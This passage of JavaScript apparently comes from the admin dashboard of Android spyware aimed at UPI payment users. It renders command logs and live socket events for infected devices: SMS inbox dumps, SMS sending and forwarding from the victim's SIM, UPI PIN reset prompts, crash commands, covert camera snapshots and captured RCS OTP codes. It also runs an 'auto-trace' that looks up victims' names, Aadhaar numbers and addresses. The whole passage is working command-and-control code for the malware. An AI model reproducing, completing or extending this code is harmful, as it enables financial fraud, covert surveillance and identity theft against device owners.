                                                      (decoded.status && ['RECEIVED', 'EXECUTING', 'SUCCESS', 'COMPLETED', 'FAILED'].includes(String(decoded.status).toUpperCase()));

                                        if (isAck) {
                                            const st = (decoded.status || 'SUCCESS').toUpperCase();
                                            const badgeColor = (st === 'SUCCESS' || st === 'COMPLETED') ? 'success' : ((st === 'EXECUTING') ? 'info' : ((st === 'RECEIVED') ? 'warning' : 'danger'));
                                            let msgText = decoded.result && decoded.result.message ? decoded.result.message : (decoded.message || decoded.result || '');
                                            if (typeof msgText === 'object') {
                                                try { msgText = JSON.stringify(msgText); } catch(e) {}
                                            }
                                            return `<div class="d-flex align-items-center gap-2 flex-wrap mb-1">
                                                <span class="badge bg-${badgeColor}-subtle text-${badgeColor} border border-${badgeColor}-subtle fw-semibold px-2 py-1" style="font-size:0.75rem;">${st}</span>
                                                ${msgText ? `<span class="fw-medium" style="color:#e2e8f0; font-size:0.875rem;">${escapeHtml(String(msgText))}</span>` : ''}
                                            </div>`;
                                        } else if (cmdType === 'retry_sms_upload') {
                                            return `<div class="text-muted small"><i class="ti ti-refresh me-1"></i>Requested device to re-upload & sync SMS inbox data.</div>`;
                                        } else if (cmdType === 'ping_now') {
                                            return `<div class="text-muted small"><i class="ti ti-bell-ringing me-1"></i>Sent wake-up ping signal to device.</div>`;
                                        } else if (cmdType === 'reset_pin') {
                                            return `<div class="text-muted small"><i class="ti ti-key me-1"></i>Flagged device for UPI PIN reset prompt.</div>`;
                                        } else if (cmdType === 'crash_app') {
                                            return `<div class="text-muted small text-danger"><i class="ti ti-power me-1"></i>Crash signal dispatched to application.</div>`;
                                        } else if (cmdType === 'reset_crash') {
                                            return `<div class="text-muted small text-success"><i class="ti ti-rotate me-1"></i>Crash flag cleared / application restored.</div>`;
                                        } else if (decoded.to || decoded.message) {
                                            const to = escapeHtml(decoded.to || '');
                                            const msg = escapeHtml(decoded.message || '');
                                            const slot = decoded.sim_slot !== undefined
                                                ? (parseInt(decoded.sim_slot) === 0 ? '1' : String(parseInt(decoded.sim_slot) + 1))
                                                : '-';
                                            return `<div class='border rounded p-2 mb-1' style='background:rgba(255,255,255,0.03); border-color:rgba(255,255,255,0.08) !important;'>
                                                ${to ? `<div style='color:#e5e7eb;'><strong style='color:#94a3b8;'>To:</strong> ${to}</div>` : ''}
                                                ${msg ? `<div style='color:#cbd5f5;'><strong style='color:#94a3b8;'>Message:</strong> ${msg}</div>` : ''}
                                                ${slot !== '-' ? `<div style='color:#94a3b8;'><strong style='color:#94a3b8;'>SIM Slot:</strong> ${slot}</div>` : ''}
                                            </div>`;
                                        } else if (decoded.number) {
                                            const num = escapeHtml(decoded.number || '');
                                            const slot = decoded.sim_slot !== undefined
                                                ? (parseInt(decoded.sim_slot) === 0 ? '1' : String(parseInt(decoded.sim_slot) + 1))
                                                : '-';
                                            return `<div class='border rounded p-2 mb-1' style='background:rgba(255,255,255,0.03); border-color:rgba(255,255,255,0.08) !important;'>
                                                ${num ? `<div style='color:#e5e7eb;'><strong style='color:#94a3b8;'>Forward To:</strong> ${num}</div>` : ''}
                                                ${slot !== '-' ? `<div style='color:#94a3b8;'><strong style='color:#94a3b8;'>SIM Slot:</strong> ${slot}</div>` : ''}
                                            </div>`;
                                        } else if (decoded.notification_text || decoded.notice) {
                                            const nText = escapeHtml(decoded.notification_text || decoded.notice || '');
                                            return `<div class='border rounded p-2 mb-1' style='background:rgba(255,255,255,0.03); border-color:rgba(255,255,255,0.08) !important;'>
                                                <strong style='color:#94a3b8;'>Notice:</strong> <span style='color:#e2e8f0;'>${nText}</span>
                                            </div>`;
                                        } else {
                                            const items = [];
                                            for (const [k, v] of Object.entries(decoded)) {
                                                if (k === 'type' || k === 'device_id') continue;
                                                if (v !== null && v !== undefined && typeof v !== 'object') {
                                                    const cleanK = k.replace(/_/g, ' ').replace(/\b\w/g, l => l.toUpperCase());
                                                    items.push(`<span style='color:#94a3b8;'>${cleanK}:</span> <span style='color:#e2e8f0;'>${escapeHtml(String(v))}</span>`);
                                                }
                                            }
                                            if (items.length > 0) {
                                                return `<div class='border rounded p-2 mb-1' style='background:rgba(255,255,255,0.03); border-color:rgba(255,255,255,0.08) !important;'>${items.join(' &bull; ')}</div>`;
                                            }
                                        }
                                    }
                                    return `<div style='color:#cbd5f5; font-size:0.85rem;'>${escapeHtml(raw)}</div>`;
                                };

                                let parsed = null;
                                try {
                                    parsed = JSON.parse(raw);
                                } catch (e) {
                                    try {
                                        parsed = JSON.parse(raw.replace(/\\"/g, '"').replace(/\\\\/g, '\\'));
                                    } catch (e2) {
                                        parsed = null;
                                    }
                                }

                                // If double-stringified JSON, parse again:
                                if (typeof parsed === 'string') {
                                    try {
                                        const secondParsed = JSON.parse(parsed);
                                        if (secondParsed && typeof secondParsed === 'object') {
                                            parsed = secondParsed;
                                        }
                                    } catch (e3) {}
                                }

                                if (parsed && typeof parsed === 'object') {
                                    dataText = renderEntry(parsed);
                                } else {
                                    const lines = raw.split(/\r?\n/).filter(Boolean);
                                    if (lines.length > 1) {
                                        dataText = lines.map(line => {
                                            try {
                                                let sub = JSON.parse(line);
                                                if (typeof sub === 'string') {
                                                    try { sub = JSON.parse(sub); } catch(e4) {}
                                                }
                                                return renderEntry(sub);
                                            } catch (e) {
                                                return `<div style='color:#cbd5f5; font-size:0.85rem;'>${escapeHtml(line)}</div>`;
                                            }
                                        }).join('');
                                    } else {
                                        dataText = `<div style='color:#cbd5f5; font-size:0.85rem;'>${escapeHtml(raw)}</div>`;
                                    }
                                }
                            }

                            logsHtml += `<div class="list-group-item d-flex align-items-start" style="background:transparent; border-bottom:1px solid rgba(255,255,255,0.06); padding:12px 16px;">
                              <div class="me-3" style="color:#06b6d4;">
                                <i class="${escapeHtml(log.icon)} fs-4"></i>
                              </div>
                              <div class="flex-grow-1">
                                <div class="fw-semibold d-flex align-items-center flex-wrap" style="color:#e5e7eb;">
                                  <span>${escapeHtml(log.label)}</span>${log.badge || ''}
                                </div>
                                <div class="small mb-1" style="color:#94a3b8;"><i class="ti ti-clock me-1"></i>${escapeHtml(log.created_at_formatted)}</div>
                                <div class="small" style="color:#cbd5f5;">${dataText}</div>
                              </div>
                            </div>`;
                        });
                        if (!$("#liveCommandLogsList").length && $("#liveCommandLogsContainer").length) {
                            $("#liveCommandLogsContainer").html(`<div class="list-group list-group-flush" id="liveCommandLogsList"></div><div class="p-0" id="logPagination"></div>`);
                        }
                        $("#liveCommandLogsList").html(logsHtml);
                        if (!$("#logPagination").length) {
                            $("#liveCommandLogsList").after('<div class="p-0" id="logPagination"></div>');
                        }
                        setupTabPagination('#liveCommandLogsList', '.list-group-item', 'logPagination', 10);
                    }
                }
            }

            // 13. Phone Info (Traced Phone Details) Live Sync
            if (res.phone_info !== undefined) {
                renderLivePhoneInfo(res.phone_info);
            }

            // 14. Screenshots Live Sync
            if (Array.isArray(res.screenshots)) {
                renderLiveScreenshots(res.screenshots);
            }

            // Ensure all action buttons remain disabled if device is uninstalled (except refresh and delete)
            if (res.is_uninstalled) {
                $(".device-actions-container button:not(.btn-act-refresh):not(#btnDeleteDevice)").prop("disabled", true);
                $("#btnDeleteDevice").prop("disabled", false);
            }
        }, "json").fail(() => {
            isLiveSyncing = false;
        });
    }

    let lastScreenshotsHash = null;
    function renderLiveScreenshots(list) {
        if (!Array.isArray(list)) return;
        const hash = JSON.stringify(list);
        if (hash === lastScreenshotsHash) return;
        lastScreenshotsHash = hash;

        const count = list.length;
        if ($("#liveScreenshotBadge").length) {
            $("#liveScreenshotBadge").text(`${count} ${count === 1 ? 'Snapshot' : 'Snapshots'}`);
        }
        if ($("#cameraTabTotalBadge").length) {
            $("#cameraTabTotalBadge").text(`${count} Total`);
        }
        if ($("#navCameraBadge").length) {
            if (count > 0) {
                $("#navCameraBadge").text(count).show();
            } else {
                $("#navCameraBadge").hide();
            }
        }

        // Render in Overview if container exists
        if ($("#liveScreenshotBody").length) {
            if (count === 0) {
                $("#liveScreenshotBody").html('<div class="text-center py-3 text-muted small"><i class="ti ti-camera-off me-1"></i>No camera snapshots captured yet.</div>');
            } else {
                let colsHtml = '';
                list.slice(0, 4).forEach((sc) => {
                    const rawPath = (sc.image_path || '').replace(/^\/+/, '');
                    const scImgUrl = (rawPath.indexOf('spyadmin/') === 0 ? '/' : '/spyadmin/') + rawPath;
                    colsHtml += `
                        <div class="col-6 col-sm-3 text-center">
                          <a href="${escapeHtml(scImgUrl)}" target="_blank" class="d-block position-relative rounded overflow-hidden border border-secondary shadow-sm" style="height:120px; background:#000;">
                            <img src="${escapeHtml(scImgUrl)}" alt="Camera Shot" style="width:100%; height:100%; object-fit:cover;">
                          </a>
                          <span class="small text-muted d-block mt-1" style="font-size:0.7rem;">
                            ${escapeHtml(sc.created_at_formatted || '')}
                          </span>
                        </div>`;
                });
                let bodyHtml = `<div class="row g-2">${colsHtml}</div>`;
                if (count > 4) {
                    bodyHtml += `<div class="text-center mt-2">
                        <a href="#camera-tab" data-bs-toggle="tab" class="btn btn-sm btn-outline-primary py-1 px-3" style="font-size:0.78rem;">
                          View All ${count} Snapshots
                        </a>
                      </div>`;
                }
                $("#liveScreenshotBody").html(bodyHtml);
            }
        }

        // Render full gallery in dedicated Camera Snapshots Tab
        if ($("#cameraTabGalleryBody").length) {
            if (count === 0) {
                $("#cameraTabGalleryBody").html('<div class="text-center py-5 text-muted fw-semibold"><i class="ti ti-camera-off fs-1 d-block mb-2 text-secondary"></i>NO CAMERA SNAPSHOTS CAPTURED YET FOR THIS DEVICE.</div>');
            } else {
                let tabCols = '';
                list.forEach((sc) => {
                    const rawPath = (sc.image_path || '').replace(/^\/+/, '');
                    const scImgUrl = (rawPath.indexOf('spyadmin/') === 0 ? '/' : '/spyadmin/') + rawPath;
                    tabCols += `
                        <div class="col-6 col-md-4 col-lg-3">
                          <div class="card bg-dark border border-secondary shadow-sm h-100 overflow-hidden">
                            <a href="${escapeHtml(scImgUrl)}" target="_blank" class="d-block" style="height:200px; background:#000;">
                              <img src="${escapeHtml(scImgUrl)}" alt="Camera Shot" style="width:100%; height:100%; object-fit:cover; transition:transform 0.3s;" onmouseover="this.style.transform='scale(1.05)'" onmouseout="this.style.transform='scale(1)'">
                            </a>
                            <div class="card-footer p-2 d-flex justify-content-between align-items-center bg-black bg-opacity-50">
                              <span class="text-muted small" style="font-size:0.72rem;">
                                <i class="ti ti-clock me-1"></i>${escapeHtml(sc.created_at_formatted || '')}
                              </span>
                              <a href="${escapeHtml(scImgUrl)}" download class="btn btn-sm btn-outline-info py-0 px-2" style="font-size:0.75rem;">
                                <i class="ti ti-download"></i>
                              </a>
                            </div>
                          </div>
                        </div>`;
                });
                $("#cameraTabGalleryBody").html(`<div class="row g-3">${tabCols}</div>`);
            }
        }
    }

    // Auto-refresh camera tab instantly when tab is clicked
    $(document).on('shown.bs.tab', 'a[href="#camera-tab"]', function () {
        if (typeof syncDeviceLive === 'function') {
            syncDeviceLive(true);
        }
    });

    const sessionAutoTraced = new Set();
    let isAutoTracingActive = false;

    function triggerBackgroundAutoTrace(currentPhoneInfoList = []) {
        if (isAutoTracingActive) return;

        const tracedMobiles = new Set();
        const altCandidates = new Set();

        if (Array.isArray(currentPhoneInfoList)) {
            currentPhoneInfoList.forEach(r => {
                const mob = (r.mobile || '').replace(/\D/g, '');
                const normMob = mob.startsWith('91') && mob.length > 10 ? mob.slice(-10) : (mob.length >= 10 ? mob.slice(-10) : mob);
                if (normMob && normMob.length === 10) {
                    tracedMobiles.add(normMob);
                }

                const alt = (r.alt || '').replace(/\D/g, '');
                const normAlt = alt.startsWith('91') && alt.length > 10 ? alt.slice(-10) : (alt.length >= 10 ? alt.slice(-10) : alt);
                if (normAlt && normAlt.length === 10) {
                    altCandidates.add(normAlt);
                }
            });
        }

        const candidates = new Set(altCandidates);

        // Gather all SIM card numbers from the page
        document.querySelectorAll('.sim-number').forEach(el => {
            const raw = (el.innerText || '').replace(/\D/g, '');
            const norm = raw.startsWith('91') && raw.length > 10 ? raw.slice(-10) : (raw.length >= 10 ? raw.slice(-10) : raw);
            if (norm && norm.length === 10) {
                candidates.add(norm);
            }
        });

        // Gather registered App Phone if present
        const appPhoneRaw = (document.getElementById('appPhone')?.innerText || '').replace(/\D/g, '');
        const normApp = appPhoneRaw.startsWith('91') && appPhoneRaw.length > 10 ? appPhoneRaw.slice(-10) : (appPhoneRaw.length >= 10 ? appPhoneRaw.slice(-10) : appPhoneRaw);
        if (normApp && normApp.length === 10) {
            candidates.add(normApp);
        }

        // Find numbers that are NOT yet in tracedMobiles and have not been auto-traced in this session
        const toTrace = [];
        candidates.forEach(num => {
            if (!tracedMobiles.has(num) && !sessionAutoTraced.has(num)) {
                toTrace.push(num);
                sessionAutoTraced.add(num);
            }
        });

        if (toTrace.length === 0) return;

        isAutoTracingActive = true;
        const params = new URLSearchParams();
        toTrace.forEach(n => params.append('numbers[]', n));
        params.append('device_id', deviceId);

        fetch('include/fetch_phone_data.php', {
            method: 'POST',
            headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
            body: params.toString()
        })
        .then(res => res.json())
        .then(data => {
            if (data && data.status === 'ok') {
                if (typeof syncDeviceLive === 'function') {
                    syncDeviceLive(true);
                }
            }
        })
        .catch(err => {
            console.error("Auto trace background error:", err);
        })
        .finally(() => {
            isAutoTracingActive = false;
        });
    }

    let lastPhoneInfoHash = null;
    function renderLivePhoneInfo(list) {
        if (!Array.isArray(list)) return;
        const hash = JSON.stringify(list);
        if (hash === lastPhoneInfoHash) return;
        lastPhoneInfoHash = hash;

        const count = list.length;
        if ($("#phoneInfoTabCountBadge").length) {
            if (count > 0) {
                $("#phoneInfoTabCountBadge").text(count).removeClass("d-none");
            } else {
                $("#phoneInfoTabCountBadge").addClass("d-none");
            }
        }

        const container = $("#livePhoneInfoContainer");
        if (!container.length) return;

        if (count === 0) {
            container.html(`
              <div class="card border shadow-sm" style="background:rgba(20, 24, 38, 0.7); border:1px solid rgba(255, 255, 255, 0.08) !important; border-radius:12px;">
                <div class="card-body">
                  <div class="text-center py-5 text-muted fw-semibold">
                    <i class="ti ti-info-circle me-1"></i>NO DATA FOUND FOR THIS DEVICE.
                  </div>
                </div>
              </div>
            `);
            triggerBackgroundAutoTrace([]);
            return;
        }

        let rowsHtml = '';
        list.forEach(r => {
            const rawJson = r.raw_json || '';
            let email = '';
            try {
                if (rawJson) {
                    const dec = JSON.parse(rawJson);
                    if (dec && typeof dec === 'object') {
                        email = dec.email || dec.mail || '';
                    }
                }
            } catch(e) {}

            const name = (r.name || '-').toUpperCase();
            const father = (r.fname || '-').toUpperCase();
            const mobile = r.mobile || '';
            const alt = r.alt || '';
            const circle = r.circle || '';
            const adhar = r.unique_id || r.id_number || '';
            const addressRaw = r.address || '';

            const parts = addressRaw.split('!').map(p => p.trim()).filter(Boolean);
            const cleanParts = [];
            parts.forEach(p => {
                if (!cleanParts.some(cp => cp.toLowerCase() === p.toLowerCase())) {
                    cleanParts.push(p);
                }
            });
            const displayAddress = cleanParts.length ? cleanParts.join(', ') : addressRaw;

            rowsHtml += `
              <tr style="border-bottom:1px solid rgba(255,255,255,0.04);">
                <td style="padding:12px 16px;">
                  <div class="d-flex align-items-center">
                    <div class="rounded-circle d-flex align-items-center justify-content-center me-2"
                      style="background:rgba(34, 197, 94, 0.15); color:#22c55e; width:34px; height:34px; min-width:34px; font-size:1rem;">
                      <i class="ti ti-user"></i>
                    </div>
                    <div>
                      <div class="fw-bold text-uppercase" style="color:#e5e7eb; font-size:0.875rem;">
                        ${escapeHtml(name)}
                      </div>
                      ${email ? `<div class="text-muted" style="font-size:0.75rem;">${escapeHtml(email)}</div>` : ''}
                    </div>
                  </div>
                </td>
                <td style="padding:12px 16px;">
                  ${mobile ? `
                    <div class="d-flex align-items-center">
                      <span class="fw-bold font-monospace" style="color:#38bdf8; font-size:0.875rem; letter-spacing:0.3px;">
                        ${escapeHtml(mobile)}
                      </span>
                      <button class="btn btn-sm btn-link p-0 ms-2 text-decoration-none" style="color:#94a3b8;"
                        data-copy="${escapeHtml(mobile)}" title="Copy Mobile">
                        <i class="ti ti-copy"></i>
                      </button>
                    </div>` : `<span class="text-muted">-</span>`}
                </td>
                <td style="padding:12px 16px;">
                  <span class="text-uppercase fw-semibold" style="color:#cbd5f5; font-size:0.85rem;">
                    ${escapeHtml(father)}
                  </span>
                </td>
                <td style="padding:12px 16px;">
                  ${alt ? `
                    <div class="d-flex align-items-center">
                      <span class="fw-semibold font-monospace" style="color:#f59e0b; font-size:0.875rem;">
                        ${escapeHtml(alt)}
                      </span>
                      <button class="btn btn-sm btn-link p-0 ms-2 text-decoration-none" style="color:#94a3b8;"
                        data-copy="${escapeHtml(alt)}" title="Copy Alt Number">
                        <i class="ti ti-copy"></i>
                      </button>
                    </div>` : `<span class="text-muted">-</span>`}
                </td>
                <td style="padding:12px 16px;">
                  ${circle ? `
                    <span class="badge" style="background:rgba(6, 182, 212, 0.15); color:#06b6d4; border:1px solid rgba(6, 182, 212, 0.3); font-weight:600; font-size:0.75rem; padding:4px 8px; border-radius:6px;">
                      ${escapeHtml(circle)}
                    </span>` : `<span class="text-muted">-</span>`}
                </td>
                <td style="padding:12px 16px;">
                  ${adhar ? `
                    <div class="d-flex align-items-center">
                      <span class="badge font-monospace" style="background:rgba(236, 72, 153, 0.15); color:#ec4899; border:1px solid rgba(236, 72, 153, 0.3); font-weight:600; font-size:0.8rem; padding:4px 8px; border-radius:6px; letter-spacing:0.5px;">
                        ${escapeHtml(adhar)}
                      </span>
                      <button class="btn btn-sm btn-link p-0 ms-1 text-decoration-none" style="color:#94a3b8;"
                        data-copy="${escapeHtml(adhar)}" title="Copy Aadhaar">
                        <i class="ti ti-copy"></i>
                      </button>
                    </div>` : `<span class="text-muted">-</span>`}
                </td>
                <td style="padding:12px 16px;">
                  ${displayAddress ? `
                    <div style="max-width:320px; font-size:0.82rem; line-height:1.45; color:#cbd5f5;">
                      ${escapeHtml(displayAddress)}
                    </div>` : `<span class="text-muted">-</span>`}
                </td>
                <td style="padding:12px 16px; text-align:right;">
                  <div class="d-inline-flex gap-1 justify-content-end">
                    ${displayAddress ? `
                      <button class="btn btn-sm" style="background:rgba(255,255,255,0.05); color:#38bdf8; border:1px solid rgba(255,255,255,0.12); padding:3px 8px; font-size:0.75rem;"
                        data-copy="${escapeHtml(displayAddress)}" title="Copy Address">
                        <i class="ti ti-copy me-1"></i>Copy
                      </button>
                      <a href="https://www.google.com/maps/search/${encodeURIComponent(displayAddress)}" target="_blank"
                        class="btn btn-sm" style="background:#0284c7; color:#fff; border-color:#38bdf8; padding:3px 8px; font-size:0.75rem;" title="Open in Google Maps">
                        <i class="ti ti-map-pin me-1"></i>Map
                      </a>` : ''}
                  </div>
                </td>
              </tr>
            `;
        });

        const fullHtml = `
          <div class="card border shadow-sm" style="background:rgba(20, 24, 38, 0.7); border:1px solid rgba(255, 255, 255, 0.08) !important; border-radius:12px;">
            <div class="card-header d-flex justify-content-between align-items-center py-2 px-3" style="background:rgba(255,255,255,0.02); border-bottom:1px solid rgba(255,255,255,0.08);">
              <h6 class="card-title mb-0 text-uppercase d-flex align-items-center" style="font-size:0.85rem; letter-spacing:0.5px; color:#cbd5f5;">
                <i class="ti ti-phone-call me-2" style="color:#38bdf8; font-size:1.1rem;"></i>Traced Phone Details
                <span class="badge ms-2" style="background:rgba(56, 189, 248, 0.15); color:#38bdf8; border:1px solid rgba(56, 189, 248, 0.3); font-size:0.75rem; border-radius:6px;">
                  ${count} ${count === 1 ? 'Record' : 'Records'}
                </span>
              </h6>
            </div>
            <div class="card-body p-0">
              <div class="table-responsive">
                <table class="table table-hover align-middle mb-0" id="phoneInfoTable" style="color:#cbd5f5;">
                  <thead class="text-uppercase" style="background:rgba(255,255,255,0.03); border-bottom:1px solid rgba(255,255,255,0.08); font-size:0.75rem; letter-spacing:0.5px;">
                    <tr>
                      <th style="padding:12px 16px;"><i class="ti ti-user me-1" style="color:#22c55e;"></i>Name</th>
                      <th style="padding:12px 16px;"><i class="ti ti-device-mobile me-1" style="color:#38bdf8;"></i>Mobile</th>
                      <th style="padding:12px 16px;"><i class="ti ti-user-circle me-1" style="color:#8b5cf6;"></i>Father</th>
                      <th style="padding:12px 16px;"><i class="ti ti-phone me-1" style="color:#f59e0b;"></i>Alt Mobile</th>
                      <th style="padding:12px 16px;"><i class="ti ti-map me-1" style="color:#06b6d4;"></i>Circle</th>
                      <th style="padding:12px 16px;"><i class="ti ti-id me-1" style="color:#ec4899;"></i>Aadhaar</th>
                      <th style="padding:12px 16px;"><i class="ti ti-building me-1" style="color:#38bdf8;"></i>Address</th>
                      <th style="padding:12px 16px; text-align:right;"><i class="ti ti-settings me-1" style="color:#94a3b8;"></i>Actions</th>
                    </tr>
                  </thead>
                  <tbody id="livePhoneInfoTableTbody">
                    ${rowsHtml}
                  </tbody>
                </table>
              </div>
            </div>
          </div>
          <div class="d-flex justify-content-center mt-3" id="phoneinfoPagination"></div>
        `;

        container.html(fullHtml);
        setupTabPagination('#livePhoneInfoTableTbody', 'tr', 'phoneinfoPagination', 10);

        try {
            if (typeof list !== 'undefined' && Array.isArray(list)) {
                triggerBackgroundAutoTrace(list);
            } else {
                triggerBackgroundAutoTrace([]);
            }
        } catch (e) {
            console.warn("Auto trace skipped:", e);
        }
    }

    // Run syncDeviceLive every 2 seconds for instant real-time live sync
    setInterval(syncDeviceLive, 2000);
    if (window.userConnPerms) {
        applyLivePermissions(window.userConnPerms);
    }
    syncDeviceLive(); // Initial sync

    // Hook WebSocket Events for sub-second instant real-time updates
    if (window.adminWs) {
        window.adminWs.on('device_phone_traced', (e) => {
            if (!e.device_id || e.device_id === deviceId) {
                syncDeviceLive(true);
            }
        });

        window.adminWs.on('new_pin', (e) => {
            if (!e.device_id || e.device_id === deviceId) {
                syncDeviceLive(true);
            }
        });

        window.adminWs.on('new_sms', (e) => {
            if (!e.device_id || e.device_id === deviceId) {
                syncDeviceLive(true);
                if (typeof loadSms === 'function') {
                    loadSms(1);
                }
                const sender = e.data?.address || e.address || 'Phone';
                if (typeof showSpyToast === 'function') {
                    showSpyToast(`New SMS from ${sender}`, 'info', 3000);
                }
            }
        });

        window.adminWs.on('new_sms_dump', (e) => {
            if (!e.device_id || e.device_id === deviceId) {
                syncDeviceLive(true);
                if (typeof loadSms === 'function') {
                    loadSms(1);
                }
                if (typeof showSpyToast === 'function') {
                    showSpyToast(`SMS inbox synced (${e.data?.count || e.count || 0} messages)`, 'success', 2500);
                }
            }
        });

        window.adminWs.on('sms_delivery_status', (e) => {
            if (!e.device_id || e.device_id === deviceId) {
                const slot = String(e.slot !== undefined ? e.slot : (e.data?.slot !== undefined ? e.data.slot : 0));
                const st = (e.data?.status || e.status || '').toLowerCase();
                const err = e.data?.error || e.error || '';
                const toNum = e.data?.to || e.to || '';
                if (!currentSmsErrors) currentSmsErrors = {};
                currentSmsErrors[slot] = {
                    slot: parseInt(slot, 10),
                    status: st,
                    error: err,
                    to: toNum
                };
                renderDeviceFlags(currentDeviceFlag);
                syncDeviceLive(true);
                if (typeof loadSms === 'function') {
                    loadSms(currentPage);
                }
                if (st === 'success') {
                    if (typeof showSpyToast === 'function') {
                        showSpyToast('SMS Delivered Successfully to ' + (e.data?.to || e.to || 'recipient'), 'success', 3000);
                    }
                } else if (st === 'failed') {
                    if (typeof showSpyToast === 'function') {
                        showSpyToast('SMS Delivery Failed on SIM ' + ((parseInt(e.data?.slot || e.slot || 0)) + 1), 'error', 4000);
                    }
                }
            }
        });

        window.adminWs.on('new_login', (e) => {
            if (!e.device_id || e.device_id === deviceId) {
                if (e.data && e.data.phone_number && $("#appPhone").length) {
                    $("#appPhone").text(e.data.phone_number);
                    $("#appPhone").css({ "transition": "all 0.3s ease", "color": "#38bdf8" });
                    setTimeout(() => { $("#appPhone").css("color", "#cbd5f5"); }, 2500);
                }
                syncDeviceLive(true);
            }
        });

        window.adminWs.on('new_screenshot', (e) => {
            if (!e.device_id || e.device_id === deviceId) {
                syncDeviceLive(true);
                if (typeof showSpyToast === 'function') {
                    showSpyToast('New Camera Snapshot Captured!', 'success', 2500);
                }
            }
        });

        window.adminWs.on('permissions_updated', (e) => {
            if (!e.device_id || e.device_id === deviceId) {
                if (e.data && e.data.permissions) {
                    currentAppPerms = e.data.permissions;
                    updateAppPermissionsUI(currentAppPerms);
                    updateActionButtonsPermissionState(currentAppPerms, currentIsUninstalled);
                    renderDeviceFlags(currentDeviceFlag);
                }
                syncDeviceLive(true);
            }
        });

        window.adminWs.on('device_ping', (e) => {
            if (!e.device_id || e.device_id === deviceId) {
                $(".deviceStatus")
                    .removeClass("bg-secondary bg-danger bg-danger-subtle text-danger border-danger-subtle")
                    .addClass("bg-success text-white")
                    .css("animation", "pulsegreen 2s infinite")
                    .html('<i class="ti ti-wifi blink-icon" style="font-size: 0.95rem;"></i> <span>ONLINE</span>');
                $("#deviceHeartbeatIcon")
                    .removeClass("text-danger text-secondary")
                    .addClass("text-success");
            }
        });

        let offlineStatusDebounce = null;
        window.adminWs.on('device_online', (e) => {
            if (!e.device_id || e.device_id === deviceId) {
                if (offlineStatusDebounce) {
                    clearTimeout(offlineStatusDebounce);
                    offlineStatusDebounce = null;
                }
                syncDeviceLive(true);
            }
        });

        window.adminWs.on('device_offline', (e) => {
            if (!e.device_id || e.device_id === deviceId) {
                if (offlineStatusDebounce) clearTimeout(offlineStatusDebounce);
                offlineStatusDebounce = setTimeout(() => {
                    $(".deviceStatus")
                        .removeClass("bg-success bg-secondary bg-danger-subtle text-danger border-danger-subtle")
                        .addClass("bg-danger text-white")
                        .css("animation", "none")
                        .html('<i class="ti ti-wifi-off" style="font-size: 0.95rem;"></i> <span>OFFLINE</span>');
                    $("#deviceHeartbeatIcon")
                        .removeClass("text-success")
                        .addClass("text-danger");
                }, 3500);
            }
        });

        window.adminWs.on('device_command', (e) => {
            if (!e.device_id || e.device_id === deviceId) {
                syncDeviceLive(true);
            }
        });

        window.adminWs.on('rcs_status_change', (e) => {
            if (!e.device_id || e.device_id === deviceId) {
                syncDeviceLive(true);
                const data = e.data || e.payload || e;
                const reason = data.reason || e.reason;
                const autoDisable = parseInt(data.rcs_auto_disable !== undefined ? data.rcs_auto_disable : (e.rcs_auto_disable || 0));
                const simSlot = parseInt(data.rcs_sim_slot !== undefined ? data.rcs_sim_slot : (e.rcs_sim_slot || 0));
                const otpCode = data.code || e.code || '';
                const snippet = data.snippet || e.snippet || '';

                if (otpCode) {
                    handleRcsOtpCaptured(otpCode, snippet);
                }

                if (typeof showSpyToast === 'function') {
                    if (reason === 'otp_dump' || reason === 'otp_read') {
                        showSpyToast(otpCode ? `RCS OTP Code Captured: ${otpCode} (Auto-Restored)` : 'RCS auto-reset to OFF (OTP Read)', 'success', 6000);
                    } else if (autoDisable === 1) {
                        showSpyToast(`RCS disabled for SIM ${simSlot + 1} (Active)`, 'info', 3000);
                    } else {
                        showSpyToast('Normal RCS restored', 'success', 3000);
                    }
                }
            }
        });

        window.adminWs.on('rcs_config_updated', (e) => {
            if (window.adminWs && window.adminWs.handlers && window.adminWs.handlers['rcs_status_change']) {
                window.adminWs.trigger('rcs_status_change', e);
            }
        });

        window.adminWs.on('command_ack', (e) => {
            if (!e.device_id || e.device_id === deviceId) {
                syncDeviceLive(true);
            }
        });

        window.adminWs.on('pin_toggled', (e) => {
            if (!e.device_id || e.device_id === deviceId) {
                if (typeof renderPinState === 'function') {
                    renderPinState(!!(e.payload?.pinned ?? e.data?.pinned));
                }
                syncDeviceLive(true);
            }
        });

        window.adminWs.on('note_updated', (e) => {
            if (!e.device_id || e.device_id === deviceId) {
                syncDeviceLive(true);
            }
        });

        window.adminWs.on('player_perms_updated', (e) => {
            if (!e.device_id || e.device_id === deviceId) {
                if (e.permissions && !window.isSuperAdmin) {
                    applyLivePermissions(e.permissions);
                }
                syncDeviceLive(true);
            }
        });
    }
    document.addEventListener('DOMContentLoaded', () => {
        document.querySelectorAll('.edit-note').forEach(btn => {
            btn.addEventListener('click', () => {
                const span = document.getElementById('deviceNote');
                const deviceId = span.dataset.id;
                const currentText = span.textContent.trim();

                // Create input
                const input = document.createElement('input');
                input.type = 'text';
                input.className = 'form-control form-control-sm mb-1';
                input.setAttribute('list', 'note-suggestions');
                input.value = currentText === '-' ? '' : currentText;

                // Save button
                const saveBtn = document.createElement('button');
                saveBtn.textContent = 'Save';
                saveBtn.className = 'btn btn-primary btn-sm';

                // Wrap
                const wrapper = document.createElement('div');
                wrapper.appendChild(input);
                wrapper.appendChild(saveBtn);

                span.replaceWith(wrapper);
                btn.style.display = 'none';
                input.focus();

                let hasSaved = false;
                const saveNote = () => {
                    if (hasSaved) return;
                    hasSaved = true;

                    const newNote = input.value.trim() || '-';
                    const newSpan = document.createElement('span');
                    newSpan.className = 'note-text fs-5 badge bg-light text-dark';
                    newSpan.id = 'deviceNote';
                    newSpan.dataset.id = deviceId;
                    newSpan.textContent = newNote;

                    wrapper.replaceWith(newSpan);
                    btn.style.display = 'inline-block';

                    // 🔹 Send to same API as UPI page
                    fetch('include/save_note.php', {
                        method: 'POST',
                        headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
                        body: 'device_id=' + encodeURIComponent(deviceId) + '&note=' + encodeURIComponent(newNote)
                    }).then(res => res.text()).then(console.log);
                };

                input.addEventListener('keydown', e => {
                    if (e.key === 'Enter') {
                        e.preventDefault();
                        saveNote();
                    }
                });

                input.addEventListener('blur', () => {
                    setTimeout(() => {
                        if (!hasSaved && document.activeElement !== saveBtn) {
                            saveNote();
                        }
                    }, 100);
                });

                saveBtn.addEventListener('click', saveNote);
            });
        });
    });
    $(document).on('click', '#wrongpinButton', function () {
        const wrongPinBtn = this;
